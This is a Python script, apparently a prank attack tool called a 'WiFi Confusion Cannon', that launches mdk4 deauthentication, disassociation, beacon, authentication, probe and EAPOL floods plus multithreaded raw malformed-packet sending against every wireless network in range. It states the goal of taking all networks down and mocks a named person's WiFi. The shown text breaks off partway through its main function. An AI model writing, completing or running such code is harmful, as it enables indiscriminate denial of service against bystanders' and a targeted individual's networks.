#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
╔══════════════════════════════════════════════════════════════════════════════╗
║  ██████╗ ██████╗ ███╗   ██╗███████╗██╗   ██╗███████╗██╗ ██████╗ ███╗   ██╗ ║
║ ██╔════╝██╔═══██╗████╗  ██║██╔════╝██║   ██║██╔════╝██║██╔═══██╗████╗  ██║ ║
║ ██║     ██║   ██║██╔██╗ ██║█████╗  ██║   ██║███████╗██║██║   ██║██╔██╗ ██║ ║
║ ██║     ██║   ██║██║╚██╗██║██╔══╝  ██║   ██║╚════██║██║██║   ██║██║╚██╗██║ ║
║ ╚██████╗╚██████╔╝██║ ╚████║██║     ╚██████╔╝███████║██║╚██████╔╝██║ ╚████║ ║
║  ╚═════╝ ╚═════╝ ╚═╝  ╚═══╝╚═╝      ╚═════╝ ╚══════╝╚═╝ ╚═════╝ ╚═╝  ╚═══╝ ║
║                                                                              ║
║  ██╗   ██╗██╗███╗   ██╗████████╗███████╗██████╗ ███████╗███████╗██████╗   ║
║  ██║   ██║██║████╗  ██║╚══██╔══╝██╔════╝██╔══██╗██╔════╝██╔════╝██╔══██╗  ║
║  ██║   ██║██║██╔██╗ ██║   ██║   █████╗  ██████╔╝███████╗█████╗  ██████╔╝  ║
║  ██║   ██║██║██║╚██╗██║   ██║   ██╔══╝  ██╔══██╗╚════██║██╔══╝  ██╔══██╗  ║
║  ╚██████╔╝██║██║ ╚████║   ██║   ██║     ██║  ██║███████║███████╗██║  ██║  ║
║   ╚═════╝ ╚═╝╚═╝  ╚═══╝   ╚═╝   ╚═╝     ╚═╝  ╚═╝╚══════╝╚══════╝╚═╝  ╚═╝  ║
╚══════════════════════════════════════════════════════════════════════════════╝
"""

import os
import sys
import time
import random
import subprocess
import threading
import signal
import socket
import struct
from datetime import datetime

# ================================================================================
# COLORS THAT MAKE PRIVACY COWS EXPLODE
# ================================================================================

class ConfusionColors:
    STATIC_WHITE = '\033[38;5;231m'
    STATIC_GRAY = '\033[38;5;250m'
    STATIC_DARK = '\033[38;5;240m'
    FUZZ_PINK = '\033[38;5;205m'
    FUZZ_PURPLE = '\033[38;5;129m'
    FUZZ_CYAN = '\033[38;5;51m'
    MALFORMED_GREEN = '\033[38;5;46m'
    MALFORMED_RED = '\033[38;5;196m'
    DEAUTH_ORANGE = '\033[38;5;214m'
    BOLD = '\033[1m'
    BLINK = '\033[5m'
    DIM = '\033[2m'
    REVERSE = '\033[7m'
    END = '\033[0m'

C = ConfusionColors

# ================================================================================
# 7 SECONDS OF ABSOLUTE STATIC CHAOS
# ================================================================================

def show_static_chaos():
    """7 seconds of brain-melting static before the menu appears"""
    
    static_art = [
        "╔════════════════════════════════════════════════════════════════════╗",
        "║  ▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓▓  ║",
        "║  ▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒  ║",
        "║  ░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░░  ║",
        "║  ████░░░░████░░░░████░░░░████░░░░████░░░░████░░░░████░░░░████  ║",
        "║  ░░░░████░░░░████░░░░████░░░░████░░░░████░░░░████░░░░████░░░░  ║",
        "║  ▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓  ║",
        "║  ▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒▓▓▓▓▒▒▒▒  ║",
        "║                                                                  ║",
        "║     ▄▄▄▄▄▄▄▄▄▄▄  ▄▄▄▄▄▄▄▄▄▄▄  ▄▄▄▄▄▄▄▄▄▄▄  ▄▄▄▄▄▄▄▄▄▄▄       ║",
        "║    ▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌      ║",
        "║    ▐░█▀▀▀▀▀▀▀█░▌▐░█▀▀▀▀▀▀▀▀▀ ▐░█▀▀▀▀▀▀▀█░▌▐░█▀▀▀▀▀▀▀▀▀       ║",
        "║    ▐░▌       ▐░▌▐░▌          ▐░▌       ▐░▌▐░▌               ║",
        "║    ▐░█▄▄▄▄▄▄▄█░▌▐░█▄▄▄▄▄▄▄▄▄ ▐░▌       ▐░▌▐░▌               ║",
        "║    ▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░▌       ▐░▌▐░▌               ║",
        "║    ▐░█▀▀▀▀▀▀▀█░▌ ▀▀▀▀▀▀▀▀▀█░▌▐░▌       ▐░▌▐░▌               ║",
        "║    ▐░▌       ▐░▌          ▐░▌▐░▌       ▐░▌▐░▌               ║",
        "║    ▐░▌       ▐░▌ ▄▄▄▄▄▄▄▄▄█░▌▐░█▄▄▄▄▄▄▄█░▌▐░█▄▄▄▄▄▄▄▄▄       ║",
        "║    ▐░▌       ▐░▌▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌▐░░░░░░░░░░░▌      ║",
        "║     ▀         ▀  ▀▀▀▀▀▀▀▀▀▀▀  ▀▀▀▀▀▀▀▀▀▀▀  ▀▀▀▀▀▀▀▀▀▀▀       ║",
        "║                                                                  ║",
        "║           🔥 💀 🔥  S T A T I C   C H A O S  🔥 💀 🔥            ║",
        "║                                                                  ║",
        "╚════════════════════════════════════════════════════════════════════╝"
    ]
    
    static_chars = ['█', '▓', '▒', '░', '▄', '▀', '■', '□', '▪', '▫', '◊', '○', '●', '💀', '🔥', '💢', '💦', '🌀']
    all_colors = [C.STATIC_WHITE, C.STATIC_GRAY, C.STATIC_DARK, C.FUZZ_PINK, C.FUZZ_PURPLE, C.MALFORMED_GREEN]
    
    print(f"{C.BOLD}{C.BLINK}")
    print("╔════════════════════════════════════════════════════════════════════╗")
    print("║  🌪️🌪️🌪️  7 SECONDS OF STATIC CONFUSION CHAOS!  🌪️🌪️🌪️  ║")
    print("╚════════════════════════════════════════════════════════════════════╝")
    print(f"{C.END}")
    
    start_time = time.time()
    end_time = start_time + 7
    
    while time.time() < end_time:
        remaining = int(end_time - time.time())
        
        for line in static_art:
            static_line = ""
            for char in line:
                if random.random() > 0.5:
                    static_line += random.choice(all_colors) + random.choice(static_chars) + C.END
                else:
                    if char != ' ':
                        static_line += random.choice(all_colors) + char + C.END
                    else:
                        static_line += char
            print(static_line)
        
        print(f"\n{C.BLINK}{C.FUZZ_PINK}⚡⚡⚡ STATIC MELTDOWN IN PROGRESS... {remaining} SECONDS REMAINING ⚡⚡⚡{C.END}")
        print(f"{C.MALFORMED_GREEN}🌀 EVERY PIXEL IS CONFUSED! THE AIR IS FUZZ! 🌀{C.END}\n")
        
        time.sleep(0.05)
        os.system('clear' if os.name == 'posix' else 'cls')
    
    # Final flash
    os.system('clear' if os.name == 'posix' else 'cls')
    print(f"{C.FUZZ_PINK}{C.BOLD}{C.BLINK}")
    print("█" * 80)
    print("⚡" * 80)
    print("💢" * 80)
    print("💦" * 80)
    print("🌀" * 80)
    print("💀" * 80)
    print(f"{C.END}")

# ================================================================================
# THE ONE BUTTON MENU (ONLY ONE BUTTON EXISTS)
# ================================================================================

def show_one_button_menu():
    """Shows the menu with ONLY ONE BUTTON that does EVERYTHING"""
    
    menu = f"""
{C.MALFORMED_GREEN}{C.BOLD}
╔══════════════════════════════════════════════════════════════════════════════╗
║                                                                              ║
║   ██████╗ ███╗   ██╗███████╗     ██████╗ ██████╗ ████████╗████████╗ ██████╗ ███╗   ██╗
║  ██╔═══██╗████╗  ██║██╔════╝    ██╔═══██╗██╔══██╗╚══██╔══╝╚══██╔══╝██╔═══██╗████╗  ██║
║  ██║   ██║██╔██╗ ██║█████╗      ██║   ██║██████╔╝   ██║      ██║   ██║   ██║██╔██╗ ██║
║  ██║   ██║██║╚██╗██║██╔══╝      ██║   ██║██╔══██╗   ██║      ██║   ██║   ██║██║╚██╗██║
║  ╚██████╔╝██║ ╚████║███████╗    ╚██████╔╝██║  ██║   ██║      ██║   ╚██████╔╝██║ ╚████║
║   ╚═════╝ ╚═╝  ╚═══╝╚══════╝     ╚═════╝ ╚═╝  ╚═╝   ╚═╝      ╚═╝    ╚═════╝ ╚═╝  ╚═══╝
║                                                                              ║
║                            ██╗   ██╗██████╗ ██████╗ ███████╗██████╗           ║
║                            ██║   ██║██╔══██╗██╔══██╗██╔════╝██╔══██╗          ║
║                            ██║   ██║██████╔╝██║  ██║█████╗  ██████╔╝          ║
║                            ██║   ██║██╔══██╗██║  ██║██╔══╝  ██╔══██╗          ║
║                            ╚██████╔╝██║  ██║██████╔╝███████╗██║  ██║          ║
║                             ╚═════╝ ╚═╝  ╚═╝╚═════╝ ╚══════╝╚═╝  ╚═╝          ║
║                                                                              ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║                          {C.FUZZ_PINK}{C.BOLD}{C.BLINK}┌──────────────────────────────────────┐{C.END}{C.MALFORMED_GREEN}                              ║
║                          {C.FUZZ_PINK}{C.BOLD}{C.BLINK}│                                      │{C.END}{C.MALFORMED_GREEN}                              ║
║                          {C.FUZZ_PINK}{C.BOLD}{C.BLINK}│   🌪️  P U S H   T H E   B U T T O N  🌪️  │{C.END}{C.MALFORMED_GREEN}                              ║
║                          {C.FUZZ_PINK}{C.BOLD}{C.BLINK}│                                      │{C.END}{C.MALFORMED_GREEN}                              ║
║                          {C.FUZZ_PINK}{C.BOLD}{C.BLINK}│     [ 1 ]  C O N F U S E   A L L     │{C.END}{C.MALFORMED_GREEN}                              ║
║                          {C.FUZZ_PINK}{C.BOLD}{C.BLINK}│                                      │{C.END}{C.MALFORMED_GREEN}                              ║
║                          {C.FUZZ_PINK}{C.BOLD}{C.BLINK}└──────────────────────────────────────┘{C.END}{C.MALFORMED_GREEN}                              ║
║                                                                              ║
║                                                                              ║
║                                    {C.DEAUTH_ORANGE}💀💢💦{C.END}                                                 ║
║                                                                              ║
║                                                                              ║
║                     {C.DIM}(There is no other button. Only chaos.){C.END}                                  ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝
{C.END}
"""
    print(menu)

# ================================================================================
# THE ULTIMATE WIFI CONFUSION CANNON
# ================================================================================

class WiFiConfusionCannon:
    """Everything in one! Deauth + Fuzz + Auth Flood + Malformed Packets + EVERYTHING"""
    
    def __init__(self, interface):
        self.interface = interface
        self.monitor_interface = None
        self.running = True
        self.processes = []
        
    def setup_monitor_mode(self):
        """Puts interface in monitor mode with MAXIMUM CONFUSION"""
        print(f"\n{C.FUZZ_PURPLE}🌀 Setting up {self.interface} in monitor mode...{C.END}")
        
        try:
            # Kill interfering processes
            subprocess.run(['airmon-ng', 'check', 'kill'], capture_output=True)
            
            # Start monitor mode
            result = subprocess.run(['airmon-ng', 'start', self.interface], capture_output=True, text=True)
            
            # Find the monitor interface
            for line in result.stdout.split('\n'):
                if 'mon' in line:
                    self.monitor_interface = line.split()[0]
                    break
            
            if not self.monitor_interface:
                self.monitor_interface = f"{self.interface}mon"
            
            print(f"{C.MALFORMED_GREEN}✓ Monitor mode active on {self.monitor_interface}{C.END}")
            return True
            
        except Exception as e:
            print(f"{C.MALFORMED_RED}✗ Failed to set monitor mode: {e}{C.END}")
            return False
    
    def deauth_everyone(self):
        """DEAUTH ATTACK - EVERY CLIENT, EVERY AP, EVERY CHANNEL"""
        print(f"\n{C.DEAUTH_ORANGE}🔪 DEAUTH ATTACK: Kicking EVERYONE off EVERYTHING!{C.END}")
        
        cmd = [
            'mdk4', self.monitor_interface, 'd',
            '-c',  # ALL channels
            '-b',  # ALL APs (broadcast)
            '-s', '1000'  # MAX SPEED
        ]
        
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(proc)
            print(f"{C.DEAUTH_ORANGE}   💢 Deauth packets flying EVERYWHERE!{C.END}")
        except Exception as e:
            print(f"{C.MALFORMED_RED}   ✗ Deauth failed: {e}{C.END}")
    
    def beacon_flood_confusion(self):
        """BEACON FLOOD WITH CONFUSING SSIDs"""
        print(f"\n{C.FUZZ_PINK}📡 BEACON FLOOD: Creating FAKE networks EVERYWHERE!{C.END}")
        
        confusing_ssids = [
            "FREE_WIFI_VIRUS",
            "PISS_COW_ATTACK",
            "🤡💀💢 CONFUSED?",
            "YOUR_NETWORK_IS_GONE",
            "MOMMY_IS_MAD",
            "WIFI_BOOM_BOOM",
            "░░▒▒▓▓██ MALFORMED ██▓▓▒▒░░",
            "DEAUTH_IN_PROGRESS",
            "💦💦💦 PISS MODE 💦💦💦",
            "APOCALYPSE_WIFI",
            "THE_MATRIX_IS_BROKEN",
            "▓▓▒▒░ UNKNOWN NETWORK ░▒▒▓▓",
            "ERROR: NETWORK NOT FOUND",
            "WIZARD_PINCH_BLOCKER",
            "GET_OUT_OF_HERE_WALTER"
        ]
        
        cmd = [
            'mdk4', self.monitor_interface, 'b',
            '-a',  # ALL channels
            '-s', '1000',  # MAX speed
            '-n', ','.join(confusing_ssids[:10])  # List of SSIDs
        ]
        
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(proc)
            print(f"{C.FUZZ_PINK}   📡 Spawning {len(confusing_ssids)} fake networks!{C.END}")
        except Exception as e:
            print(f"{C.MALFORMED_RED}   ✗ Beacon flood failed: {e}{C.END}")
    
    def authentication_flood(self):
        """AUTH FLOOD - Make APs CRY with authentication requests"""
        print(f"\n{C.FUZZ_PURPLE}🔐 AUTH FLOOD: Making APs authenticate EVERYONE!{C.END}")
        
        cmd = [
            'mdk4', self.monitor_interface, 'a',
            '-a',  # ALL APs
            '-s', '1000',  # MAX speed
            '-m'  # Random MACs
        ]
        
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(proc)
            print(f"{C.FUZZ_PURPLE}   🔑 Sending 1000 auth requests/second!{C.END}")
        except Exception as e:
            print(f"{C.MALFORMED_RED}   ✗ Auth flood failed: {e}{C.END}")
    
    def fuzz_attack(self):
        """FUZZ ATTACK - MALFORMED PACKETS THAT BREAK EVERYTHING"""
        print(f"\n{C.MALFORMED_GREEN}🌀 FUZZ ATTACK: Sending MALFORMED packets!{C.END}")
        
        # Multiple fuzzing techniques
        fuzz_modes = [
            ['f', '-f'],  # Basic fuzz
            ['f', '-f', '-m'],  # Maximum fuzz
            ['f', '-f', '-c'],  # Channel fuzz
            ['f', '-f', '-x', '0'],  # Random fuzz
            ['f', '-f', '-y', '1'],  # More random
            ['f', '-f', '-t', '1'],  # Timeout fuzz
        ]
        
        for mode in fuzz_modes:
            cmd = ['mdk4', self.monitor_interface] + mode
            try:
                proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                self.processes.append(proc)
                print(f"{C.MALFORMED_GREEN}   🌀 Fuzz mode: {mode}{C.END}")
            except:
                pass
    
    def probe_request_flood(self):
        """PROBE REQUEST FLOOD - EVERYONE IS LOOKING FOR EVERYTHING"""
        print(f"\n{C.STATIC_WHITE}🔍 PROBE FLOOD: Scanning for EVERY network!{C.END}")
        
        cmd = [
            'mdk4', self.monitor_interface, 'p',
            '-c',  # ALL channels
            '-s', '1000'  # MAX speed
        ]
        
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(proc)
            print(f"{C.STATIC_WHITE}   🔍 1000 probes/second!{C.END}")
        except Exception as e:
            print(f"{C.MALFORMED_RED}   ✗ Probe flood failed: {e}{C.END}")
    
    def disassociation_flood(self):
        """DISASSOCIATION FLOOD - EVEN MORE KICKING"""
        print(f"\n{C.DEAUTH_ORANGE}🚪 DISASSOC FLOOD: Kicking EVERYONE again!{C.END}")
        
        cmd = [
            'mdk4', self.monitor_interface, 'd',
            '-c',  # ALL channels
            '-b',  # ALL APs
            '-s', '1000'  # MAX speed
        ]
        
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(proc)
            print(f"{C.DEAUTH_ORANGE}   🚪 Disassociation packets EVERYWHERE!{C.END}")
        except Exception as e:
            print(f"{C.MALFORMED_RED}   ✗ Disassoc failed: {e}{C.END}")
    
    def wps_attack(self):
        """WPS BRUTEFORCE - BREAK WPS LOCKS"""
        print(f"\n{C.FUZZ_PINK}🔑 WPS ATTACK: Cracking ALL the WPS!{C.END}")
        
        cmd = [
            'mdk4', self.monitor_interface, 'w',
            '-e'  # EAPOL start flood
        ]
        
        try:
            proc = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.processes.append(proc)
            print(f"{C.FUZZ_PINK}   🔑 WPS pins flying EVERYWHERE!{C.END}")
        except:
            pass
    
    def send_malformed_scapy_packets(self):
        """Send COMPLETELY MALFORMED packets using raw sockets"""
        print(f"\n{C.MALFORMED_RED}💀 SCAPY MODE: Sending PURE CHAOS packets!{C.END}")
        
        def malformed_packet_loop():
            sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
            
            while self.running:
                try:
                    # Create a TOTALLY MALFORMED packet
                    malformed = bytearray()
                    
                    # Random MAC addresses (not even valid!)
                    for _ in range(6):
                        malformed.append(random.randint(0, 255))
                    
                    # Another random MAC for destination
                    for _ in range(6):
                        malformed.append(random.randint(0, 255))
                    
                    # Random length field (sometimes too long, sometimes too short)
                    malformed.append(random.randint(0, 255))
                    malformed.append(random.randint(0, 255))
                    
                    # Random payload of RANDOM LENGTH
                    payload_len = random.randint(1, 1500)
                    for _ in range(payload_len):
                        malformed.append(random.randint(0, 255))
                    
                    # Sometimes truncate the packet (malformed!)
                    if random.random() > 0.5:
                        malformed = malformed[:random.randint(10, len(malformed)-1)]
                    
                    # Send on the monitor interface
                    sock.sendto(bytes(malformed), (self.monitor_interface, 0))
                    
                except:
                    pass
                
                time.sleep(0.0001)  # MAXIMUM SPEED
        
        for _ in range(10):  # 10 threads of malformed packets
            thread = threading.Thread(target=malformed_packet_loop, daemon=True)
            thread.start()
        
        print(f"{C.MALFORMED_RED}   💀 10 threads of PURE MALFORMED CHAOS!{C.END}")
    
    def fire_everything(self):
        """LAUNCH ALL ATTACKS SIMULTANEOUSLY"""
        print(f"\n{C.FUZZ_PINK}{C.BOLD}{C.BLINK}")
        print("═" * 80)
        print("🌪️🌪️🌪️  CON-FUZZ-ION CANNON FIRING!  🌪️🌪️🌪️")
        print("═" * 80)
        print(f"{C.END}")
        
        print(f"\n{C.MALFORMED_GREEN}🎯 Target: ALL WiFi networks within range{C.END}")
        print(f"{C.FUZZ_PURPLE}🔫 Mode: TOTAL CONFUSION + DEATH BY A THOUSAND PACKETS{C.END}")
        print(f"{C.DEAUTH_ORANGE}💢 Objective: Make ALL networks EXTRA DOWN{C.END}\n")
        
        # Launch ALL attacks
        self.deauth_everyone()
        time.sleep(0.5)
        
        self.beacon_flood_confusion()
        time.sleep(0.5)
        
        self.authentication_flood()
        time.sleep(0.5)
        
        self.fuzz_attack()
        time.sleep(0.5)
        
        self.probe_request_flood()
        time.sleep(0.5)
        
        self.disassociation_flood()
        time.sleep(0.5)
        
        self.wps_attack()
        time.sleep(0.5)
        
        self.send_malformed_scapy_packets()
        
        print(f"\n{C.FUZZ_PINK}{C.BOLD}{C.BLINK}")
        print("═" * 80)
        print("💥💥💥  ALL SYSTEMS: CONFUSED!  ALL NETWORKS: DOWN!  💥💥💥")
        print("═" * 80)
        print(f"{C.END}")
        
        print(f"\n{C.MALFORMED_GREEN}✨ Status:{C.END}")
        print(f"   {C.DEAUTH_ORANGE}🔥 Deauth: Kicking EVERYONE off{C.END}")
        print(f"   {C.FUZZ_PINK}📡 Beacon: {len(self.processes)} fake networks appearing{C.END}")
        print(f"   {C.FUZZ_PURPLE}🔐 Auth: APs are CRYING from requests{C.END}")
        print(f"   {C.MALFORMED_GREEN}🌀 Fuzz: Malformed packets EVERYWHERE{C.END}")
        print(f"   {C.STATIC_WHITE}🔍 Probe: Scanning ALL the things{C.END}")
        print(f"   {C.MALFORMED_RED}💀 Scapy: Pure chaos packets in the air{C.END}")
        
        print(f"\n{C.BLINK}{C.FUZZ_PINK}💢💢💢 WALTER CRONIC KITE'S WIFI IS PISSING ITSELF! 💢💢💢{C.END}\n")
        
        try:
            while self.running:
                time.sleep(1)
                # Show live packet count
                print(f"\r{C.STATIC_GRAY}[{datetime.now().strftime('%H:%M:%S')}] 💦 Chaos ongoing... {len(self.processes)} attack threads active {C.END}", end="")
        except KeyboardInterrupt:
            self.stop()
    
    def stop(self):
        """Stop ALL the chaos"""
        self.running = False
        print(f"\n\n{C.MALFORMED_GREEN}🛑 Stopping all confusion attacks...{C.END}")
        
        for proc in self.processes:
            try:
                proc.terminate()
            except:
                pass
        
        # Clean up monitor mode
        try:
            subprocess.run(['airmon-ng', 'stop', self.monitor_interface], capture_output=True)
            subprocess.run(['service', 'network-manager', 'restart'], capture_output=True)
        except:
            pass
        
        print(f"{C.FUZZ_PINK}✨ All done! The air is quiet again... for now. ✨{C.END}")

# ================================================================================
# MAIN - THE ONE BUTTON EXPERIENCE
# ================================================================================

def find_wireless_interface():
    """Finds a wireless interface automatically"""
    try:
        result = subprocess.run(['iwconfig'], capture_output=True, text=True)
        for line in result.stdout.split('\n'):
            if 'IEEE 802.11' in line:
                return line.split()[0]
    except:
        pass
    
    print(f"{C.MALFORMED_RED}⚠️ No wireless interface found! Plug in a wifi card!{C.END}")
    return None

def main():
    """THE ONE BUTTON WONDER"""
    
    # Check for root
    if os.geteuid() != 0:
        print(f"{C.MALFORM